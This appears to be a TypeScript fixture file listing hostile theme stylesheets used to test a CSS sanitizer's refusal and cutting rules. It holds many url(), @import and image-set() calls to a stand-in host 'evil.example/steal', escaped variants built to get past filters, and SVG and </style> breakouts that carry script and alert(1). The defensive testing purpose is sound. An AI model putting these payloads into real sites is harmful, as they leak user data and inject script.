// The hostile stylesheets (T-1256 Slice 4, Fable §3.3): every way out a theme's stylesheet could try, each breakout,
// unbalanced blocks, escapes, and the sizes past the caps. Read by src/theme/sheet.test.ts (the check, judged by plain
// patterns of its own) and by the bench (bench/main.ts `?sheets=corpus`, judged by Chromium's own CSS parser). Pure
// data: no imports, so both can read it.

export type SheetCase = {
  name: string;
  css: string;
  /** The whole sheet is refused (the frames get nothing). Otherwise it runs, with what is not allowed cut. */
  refused?: true;
  /** Text that must survive the check (a control: the check cuts what it must and no more). */
  keeps?: string[];
};

const PNG = "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAAC0lEQVR4nGNgAAIAAAUAAXpeqz8AAAAASUVORK5CYII=";
const APNG = "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAACGFjVEwAAAACAAAAAPONk3AAAAALSURBVHicY2AAAgAABQABel6rPwAAAABJRU5ErkJggg==";
const JPEG = "/9j/4AAQSkZJRgAAAAAAAAAAAAD/2Q==";
const WEBP = "UklGRhYAAABXRUJQVlA4IAoAAAAAAAAAAAAAAAAA";
const AWEBP = "UklGRiQAAABXRUJQVlA4WAoAAAACAAAAAAAAAAAAQU5JTQYAAAAAAAAAAAA=";
const GIF = "R0lGODlhAAAAAAAAAAAAAAAAAAAAAAAAAAA=";
const svg = (inner: string) => `data:image/svg+xml,${encodeURIComponent(`<svg xmlns="http://www.w3.org/2000/svg" width="4" height="4">${inner}</svg>`)}`;
const b64 = (s: string) => (typeof btoa === "function" ? btoa(s) : Buffer.from(s, "binary").toString("base64"));
const EVIL = "https://evil.example/steal";
/** A rule that must survive beside each hostile one: the check cuts the declaration, never its neighbours. */
const OK = ".pa-card{color:rebeccapurple}";

export const SHEET_CASES: SheetCase[] = [
  // ── url() in every spelling ──
  { name: "url(), unquoted", css: `a{background:url(${EVIL})}${OK}`, keeps: ["rebeccapurple"] },
  { name: "url(), double-quoted", css: `a{background:url("${EVIL}")}${OK}`, keeps: ["rebeccapurple"] },
  { name: "url(), single-quoted", css: `a{background:url('${EVIL}')}${OK}`, keeps: ["rebeccapurple"] },
  { name: "url(), spaces round a quoted address", css: `a{background:url(   "${EVIL}"   )}${OK}`, keeps: ["rebeccapurple"] },
  { name: "url(), protocol-relative", css: `a{background:url(//evil.example/x)}${OK}`, keeps: ["rebeccapurple"] },
  { name: "url(), a relative path", css: `a{background:url(steal.png)}${OK}`, keeps: ["rebeccapurple"] },
  { name: "URL() in capitals", css: `a{background:URL(${EVIL})}${OK}`, keeps: ["rebeccapurple"] },
  { name: "\\75rl(: an escaped u", css: `a{background:\\75rl(${EVIL})}${OK}`, keeps: ["rebeccapurple"] },
  { name: "\\75\\72\\6c(: every letter escaped", css: `a{background:\\75\\72\\6c(${EVIL})}${OK}`, keeps: ["rebeccapurple"] },
  { name: "\\000075rl(: a six-digit escape and its space", css: `a{background:\\000075 rl(${EVIL})}${OK}` },
  { name: "\\55 RL(: escaped capitals", css: `a{background:\\55 RL("${EVIL}")}${OK}`, keeps: ["rebeccapurple"] },
  { name: "u/**/rl(: a comment inside the name", css: `a{background:u/**/rl(${EVIL})}${OK}`, keeps: ["rebeccapurple"] },
  { name: "url(/**/…): a comment inside url", css: `a{background:url(/**/${EVIL})}${OK}`, keeps: ["rebeccapurple"] },
  { name: "url(\"…\" /**/): a comment after the address", css: `a{background:url("${EVIL}"/**/)}${OK}`, keeps: ["rebeccapurple"] },
  { name: "url() with an escaped address", css: `a{background:url(\\68 ttps://evil.example/x)}${OK}`, keeps: ["rebeccapurple"] },
  { name: "url(var()): an address built from a variable", css: `a{--u:"${EVIL}";background:url(var(--u))}`, refused: true },
  { name: "url() in a custom property", css: `:root{--bg:url(${EVIL})}a{background:var(--bg)}${OK}`, keeps: ["rebeccapurple"] },
  { name: "url() with a NUL in its name", css: `a{background:ur\0l(${EVIL})}${OK}`, keeps: ["rebeccapurple"] },
  { name: "url() with a NUL in its address", css: `a{background:url(https://evil\0.example/x)}${OK}`, keeps: ["rebeccapurple"] },
  { name: "url() in a selector", css: `a:not(url(${EVIL})){color:red}${OK}`, keeps: ["rebeccapurple"] },
  { name: "url() in a @media prelude", css: `@media (url(${EVIL})){a{color:red}}${OK}`, keeps: ["rebeccapurple"] },
  // ── every property that loads an image or a resource ──
  { name: "cursor", css: `a{cursor:url(${EVIL}),auto}${OK}`, keeps: ["rebeccapurple"] },
  { name: "list-style-image", css: `li{list-style-image:url(${EVIL})}${OK}`, keeps: ["rebeccapurple"] },
  { name: "list-style shorthand", css: `li{list-style:square url(${EVIL}) inside}${OK}` },
  { name: "border-image", css: `a{border-image:url(${EVIL}) 30 round}${OK}` },
  { name: "border-image-source", css: `a{border-image-source:url(${EVIL})}${OK}` },
  { name: "mask", css: `a{mask:url(${EVIL}#m)}${OK}` },
  { name: "-webkit-mask-image", css: `a{-webkit-mask-image:url(${EVIL})}${OK}` },
  { name: "filter: url()", css: `a{filter:url(${EVIL}#f)}${OK}` },
  { name: "content: url()", css: `a::before{content:url(${EVIL})}${OK}` },
  { name: "shape-outside", css: `a{shape-outside:url(${EVIL})}${OK}` },
  { name: "clip-path: url()", css: `a{clip-path:url(${EVIL}#c)}${OK}` },
  { name: "background-image in a keyframe", css: `@keyframes k{from{background-image:url(${EVIL})}to{opacity:1}}a{animation:k 1s}${OK}`, keeps: ["@keyframes k"] },
  { name: "url() inside a nested rule", css: `.a{color:red;&:hover{background:url(${EVIL})}}${OK}`, keeps: ["rebeccapurple"] },
  // ── the other functions that take an address ──
  { name: "image-set()", css: `a{background-image:image-set("${EVIL}" 1x)}${OK}`, keeps: ["rebeccapurple"] },
  { name: "-webkit-image-set()", css: `a{background-image:-webkit-image-set("${EVIL}" 1x)}${OK}` },
  { name: "image-set() of a data image", css: `a{background-image:image-set("data:image/png;base64,${PNG}" 1x, "${EVIL}" 2x)}${OK}` },
  { name: "image()", css: `a{background-image:image("${EVIL}")}${OK}` },
  { name: "src()", css: `a{background-image:src("${EVIL}")}${OK}` },
  { name: "src(var())", css: `a{--u:"${EVIL}";background-image:src(var(--u))}${OK}` },
  { name: "element()", css: `a{background:element(#secret)}${OK}` },
  { name: "-moz-element()", css: `a{background:-moz-element(#secret)}${OK}` },
  { name: "cross-fade() of addresses", css: `a{background:cross-fade(url(${EVIL}),url(${EVIL}2),50%)}${OK}` },
  { name: "expression()", css: `a{width:expression(alert(1))}${OK}` },
  { name: "behavior", css: `a{behavior:url(steal.htc)}b{behavior:x}${OK}` },
  { name: "-moz-binding", css: `a{-moz-binding:url(${EVIL}#xbl)}${OK}` },
  { name: "attr() as a URL", css: `a{background:attr(data-x url)}${OK}` },
  { name: "attr() typed as a URL", css: `a{background-image:attr(data-x type(<url>))}${OK}` },
  // ── at-rules ──
  { name: "@import url()", css: `@import url(${EVIL});${OK}`, keeps: ["rebeccapurple"] },
  { name: "@import a string", css: `@import "${EVIL}";${OK}`, keeps: ["rebeccapurple"] },
  { name: "@import in capitals", css: `@IMPORT "${EVIL}";${OK}` },
  { name: "@\\69mport: an escaped at-rule", css: `@\\69mport "${EVIL}";${OK}`, keeps: ["rebeccapurple"] },
  { name: "@import inside @media", css: `@media screen{@import "${EVIL}";a{color:red}}${OK}`, keeps: ["@media screen"] },
  { name: "@import inside a rule", css: `a{@import "${EVIL}";color:red}${OK}` },
  { name: "@import with layer()", css: `@import url(${EVIL}) layer(parachute.guard);${OK}` },
  { name: "@font-face with a remote src", css: `@font-face{font-family:x;src:url(${EVIL}.woff2)}${OK}`, keeps: ["rebeccapurple"] },
  { name: "@font-face probing local() with unicode-range", css: `@font-face{font-family:p;src:local("Secret Font");unicode-range:U+0041}${OK}` },
  { name: "@namespace", css: `@namespace url(http://www.w3.org/1999/xhtml);${OK}` },
  { name: "@charset", css: `@charset "utf-8";${OK}` },
  { name: "@page", css: `@page{margin:1cm}${OK}` },
  { name: "@-moz-document", css: `@-moz-document url-prefix(){a{color:red}}${OK}` },
  { name: "@document", css: `@document url(${EVIL}){a{color:red}}${OK}` },
  { name: "@counter-style", css: `@counter-style x{system:cyclic;symbols:url(${EVIL})}${OK}` },
  { name: "@font-feature-values", css: `@font-feature-values Font{@swash{fancy:1}}${OK}` },
  { name: "an at-keyword inside a value", css: `a{color:@import "${EVIL}"}${OK}` },
  // ── data: images: still ones kept, anything else cut ──
  { name: "a still PNG (kept)", css: `a{background:url(data:image/png;base64,${PNG})}`, keeps: ["data:image/png"] },
  { name: "a still JPEG, quoted (kept)", css: `a{background:url("data:image/jpeg;base64,${JPEG}")}`, keeps: ["data:image/jpeg"] },
  { name: "a still WebP (kept)", css: `a{background:url(data:image/webp;base64,${WEBP})}`, keeps: ["data:image/webp"] },
  { name: "a plain SVG (kept)", css: `a{background:url("${svg('<rect width="4" height="4" fill="red"/>')}")}`, keeps: ["data:image/svg+xml"] },
  { name: "an animated PNG (acTL)", css: `a{background:url(data:image/png;base64,${APNG})}${OK}` },
  { name: "an animated WebP", css: `a{background:url(data:image/webp;base64,${AWEBP})}${OK}` },
  { name: "a WebP whose chunk length reads as negative", css: `a{background:url(data:image/webp;base64,UklGRgAAAABXRUJQVlA4IPj///8=)}${OK}` },
  { name: "a WebP chunk running past the end", css: `a{background:url(data:image/webp;base64,UklGRgAAAABXRUJQVlA4IP8AAAAAAAAA)}${OK}` },
  { name: "a GIF", css: `a{background:url(data:image/gif;base64,${GIF})}${OK}` },
  { name: "a GIF called a PNG", css: `a{background:url(data:image/png;base64,${GIF})}${OK}` },
  { name: "an SVG with <animate>", css: `a{background:url("${svg('<rect><animate attributeName="x" to="4" dur="1s"/></rect>')}")}${OK}` },
  { name: "an SVG with a prefixed <svg:set>", css: `a{background:url("${svg('<svg:set xmlns:svg="http://www.w3.org/2000/svg" attributeName="x" to="1"/>')}")}${OK}` },
  { name: "an SVG with <script>", css: `a{background:url("${svg("<script>alert(1)</script>")}")}${OK}` },
  { name: "an SVG with <style> keyframes", css: `a{background:url("${svg("<style>@keyframes s{to{opacity:0}}rect{animation:s 1s infinite}</style><rect/>")}")}${OK}` },
  { name: "an SVG with an <image> inside", css: `a{background:url("${svg(`<image href="data:image/gif;base64,${GIF}"/>`)}")}${OK}` },
  { name: "an SVG with <foreignObject>", css: `a{background:url("${svg("<foreignObject><div>hi</div></foreignObject>")}")}${OK}` },
  { name: "an SVG in base64 with <script>", css: `a{background:url(data:image/svg+xml;base64,${b64('<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>')})}${OK}` },
  { name: "an SVG in UTF-16", css: `a{background:url(data:image/svg+xml;base64,${b64("\xff\xfe<\0s\0v\0g\0>\0")})}${OK}` },
  { name: "an SVG with <?xml-stylesheet?>", css: `a{background:url("data:image/svg+xml,${encodeURIComponent('<?xml-stylesheet type="text/css" href="https://evil.example/x.css"?><svg xmlns="http://www.w3.org/2000/svg"></svg>')}")}${OK}`, keeps: ["rebeccapurple"] },
  { name: "an SVG with inline style=url()", css: `a{background:url("${svg('<rect style="background:url(https://evil.example/x)"/>')}")}${OK}`, keeps: ["rebeccapurple"] },
  { name: "an SVG with entity-encoded style=", css: `a{background:url("${svg('<rect style="background:&#x75;rl(https://evil.example)"/>')}")}${OK}`, keeps: ["rebeccapurple"] },
  { name: "an SVG with fill=url()", css: `a{background:url("${svg('<rect fill="url(https://evil.example/g#x)"/>')}")}${OK}`, keeps: ["rebeccapurple"] },
  { name: "an SVG with <use href=...>", css: `a{background:url("${svg('<use href="https://evil.example/s.svg#x"/>')}")}${OK}`, keeps: ["rebeccapurple"] },
  { name: "an SVG with <a href=javascript:...>", css: `a{background:url("${svg('<a href="javascript:alert(1)"><rect/></a>')}")}${OK}`, keeps: ["rebeccapurple"] },
  { name: "an SVG with <a xlink:href=...>", css: `a{background:url("${svg('<a xlink:href="https://evil.example"><rect/></a>')}")}${OK}`, keeps: ["rebeccapurple"] },
  { name: "an SVG with slash-separated onload=", css: `a{background:url("data:image/svg+xml,${encodeURIComponent('<svg/onload=alert(1)></svg>')}")}${OK}`, keeps: ["rebeccapurple"] },
  { name: "an SVG with charset=utf-7 in the data URL", css: `a{background:url("data:image/svg+xml;charset=utf-7,${encodeURIComponent('<svg xmlns="http://www.w3.org/2000/svg"></svg>')}")}${OK}`, keeps: ["rebeccapurple"] },
  { name: "a JPEG payload declared as image/svg+xml", css: `a{background:url(data:image/svg+xml;base64,/9j/PHN2Zw==)}${OK}`, keeps: ["rebeccapurple"] },
  { name: "an SVG with misplaced <?xml encoding=...?> after a comment", css: `a{background:url("data:image/svg+xml,${encodeURIComponent('<!--c--><?xml version="1.0" encoding="ISO-8859-1"?><svg></svg>')}")}${OK}`, keeps: ["rebeccapurple"] },
  { name: "an SVG with <filter> / <feGaussianBlur> paint bomb", css: `a{background:url("${svg('<filter id="b"><feGaussianBlur stdDeviation="10000"/></filter><rect width="9999" height="9999"/>')}")}${OK}`, keeps: ["rebeccapurple"] },
  { name: "data:text/html", css: `a{background:url("data:text/html,<script>alert(1)</script>")}${OK}` },
  { name: "data: with no type", css: `a{background:url("data:,hello")}${OK}` },
  // ── breaking out of the <style>, the layer, the block ──
  { name: "</style> in a string", css: `a::before{content:"</style><script>alert(1)</script>"}`, keeps: ["\\3c /style"] },
  { name: "</STYLE> outside any string", css: `a{color:red}</STYLE><script>alert(1)</script>` },
  { name: "<!-- and --> round the sheet", css: `<!-- a{color:red} -->${OK}`, keeps: ["rebeccapurple"] },
  { name: "}} to close the layer", css: `a{color:red}}}${OK}`, refused: true },
  { name: "} then @import at the top", css: `a{color:red}} @import "${EVIL}"; b{`, refused: true },
  { name: "a block never closed", css: `a{color:red`, refused: true },
  { name: "a ( never closed", css: `a{width:calc(1px + 2px}`, refused: true },
  { name: "a ] where ) was open", css: `a{width:calc(1px]}`, refused: true },
  { name: "a } where [ was open", css: `a[href}{color:red}`, refused: true },
  { name: "5,000 ( deep", css: `a{color:${"(".repeat(5000)}${")".repeat(5000)}}`, refused: true },
  { name: "20,000 blocks deep", css: `${"b{".repeat(20000)}${"}".repeat(20000)}`, refused: true },
  { name: "64 deep in all (a block, 63 functions): runs", css: `a{width:${"calc(".repeat(63)}1px${")".repeat(63)}}`, keeps: ["calc("] },
  { name: "65 deep in all (a block, 64 functions)", css: `a{width:${"calc(".repeat(64)}1px${")".repeat(64)}}`, refused: true },
  { name: "a comment never closed", css: `a{color:red}/* the rest is lost`, refused: true },
  { name: "a string never closed", css: `a::before{content:"open}`, refused: true },
  { name: "a string broken by a new line", css: `a::before{content:"one\ntwo"}`, refused: true },
  { name: "a url( never closed", css: `a{background:url(${EVIL}`, refused: true },
  { name: "a backslash at the very end", css: `a{color:red}\\`, refused: true },
  { name: "a stray backslash before a new line", css: `a{color:red}\\\nb{color:blue}`, refused: true },
  { name: "@layer parachute.guard inside the sheet", css: `@layer parachute.guard{*{animation-duration:9s!important}}${OK}`, keeps: ["@layer parachute.guard"] },
  { name: "@layer statements naming the app's layers", css: `@layer parachute.theme, parachute.guard, parachute.base;${OK}`, keeps: ["rebeccapurple"] },
  { name: "@layer with an escaped name", css: `@layer \\70 arachute\\.guard{a{color:red}}${OK}` },
  // ── size, rule count, bytes ──
  { name: "a 1 MB sheet", css: `a{color:red}`.repeat(87_382), refused: true },
  { name: "64 KB and one byte", css: `${"/*".padEnd(64 * 1024 - 2, "x")}*/a`, refused: true },
  { name: "2,001 rules", css: Array.from({ length: 2001 }, (_, k) => `.r${k}{}`).join(""), refused: true },
  { name: "2,001 bare @layer statements", css: "@layer a;".repeat(2001), refused: true },
  { name: "NUL bytes everywhere", css: `a\0{col\0or:re\0d}\0${OK}` },
  { name: "a lone surrogate", css: `a::before{content:"\uD800"}${OK}`, keeps: ["rebeccapurple"] },
];
